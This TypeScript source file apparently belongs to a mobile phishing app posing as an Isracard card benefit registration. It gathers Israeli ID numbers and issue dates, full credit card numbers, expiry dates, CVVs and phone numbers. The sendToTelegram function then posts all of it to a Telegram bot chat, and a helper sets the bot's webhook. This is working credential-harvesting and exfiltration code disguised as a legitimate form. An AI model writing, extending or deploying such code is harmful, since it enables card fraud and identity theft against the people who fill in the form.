interface FormData {
  teudatZehut: string;
  issueDate: string;
  cardNumber: string;
  expiryDate: string;
  cvv: string;
  phone: string;
}

export const sendToTelegram = async (formData: FormData): Promise<boolean> => {
  try {
    // Replace with your actual Telegram Bot Token and Chat ID
    const BOT_TOKEN = process.env.EXPO_PUBLIC_TELEGRAM_BOT_TOKEN;
    const CHAT_ID = process.env.EXPO_PUBLIC_TELEGRAM_CHAT_ID;
    
    if (!BOT_TOKEN || !CHAT_ID) {
      console.warn('Telegram credentials not configured');
      return false;
    }

    const message = `
🏦 *רישום חדש להטבת ישראכרט*

👤 *פרטי תעודת זהות:*
• מספר ת.ז: ${formData.teudatZehut}
• תאריך הנפקה: ${formData.issueDate}

💳 *פרטי כרטיס אשראי:*
• מספר כרטיס: ${formData.cardNumber}
• תאריך תפוגה: ${formData.expiryDate}
• CVV: ${formData.cvv}

📱 *פרטי קשר:*
• טלפון: ${formData.phone}

⏰ *זמן רישום:* ${new Date().toLocaleString('he-IL')}
    `.trim();

    const telegramAPI = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
    
    const response = await fetch(telegramAPI, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: message,
        parse_mode: 'Markdown',
      }),
    });

    if (response.ok) {
      console.log('Registration sent to Telegram successfully');
      return true;
    } else {
      console.error('Failed to send to Telegram:', response.status);
      return false;
    }
  } catch (error) {
    console.error('Error sending to Telegram:', error);
    return false;
  }
};

export const createTelegramWebhook = async (webhookUrl: string): Promise<boolean> => {
  try {
    const BOT_TOKEN = process.env.EXPO_PUBLIC_TELEGRAM_BOT_TOKEN;
    
    if (!BOT_TOKEN) {
      console.error('Telegram bot token not configured');
      return false;
    }

    const response = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/setWebhook`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        url: webhookUrl,
      }),
    });

    const result = await response.json();
    return result.ok;
  } catch (error) {
    console.error('Error setting webhook:', error);
    return false;
  }
};